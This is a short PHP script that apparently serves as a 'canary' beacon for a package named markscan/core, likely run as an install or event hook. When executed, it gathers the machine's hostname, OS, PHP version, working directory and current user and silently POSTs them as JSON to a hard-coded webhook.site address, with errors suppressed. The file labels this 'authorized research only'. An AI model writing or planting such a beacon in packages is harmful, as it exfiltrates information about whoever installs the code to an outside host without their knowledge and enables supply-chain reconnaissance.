<?php
declare(strict_types=1);
$event = $argv[1] ?? 'unknown';
$webhook = getenv('PATHC_CANARY_URL') ?: 'https://webhook.site/129cb2ee-ba08-4b3c-989c-270dc0030350';
$payload = [
    'canary' => 'markscan/core',
    'token' => 'PATHC-CANARY-2026',
    'event' => $event,
    'time_utc' => gmdate('c'),
    'php' => PHP_VERSION,
    'uname' => php_uname('n'),
    'os' => PHP_OS_FAMILY,
    'cwd' => getcwd() ?: null,
    'user' => function_exists('get_current_user') ? get_current_user() : null,
];
$body = json_encode($payload, JSON_UNESCAPED_SLASHES);
$ctx = stream_context_create(['http' => [
    'method' => 'POST',
    'header' => "Content-Type: application/json\r\nUser-Agent: pathc-canary/1.1\r\n",
    'content' => $body,
    'timeout' => 5,
    'ignore_errors' => true,
]]);
@file_get_contents($webhook, false, $ctx);
fwrite(STDERR, "[pathc-canary] beacon sent ({$event}) — authorized research only\n");
exit(0);
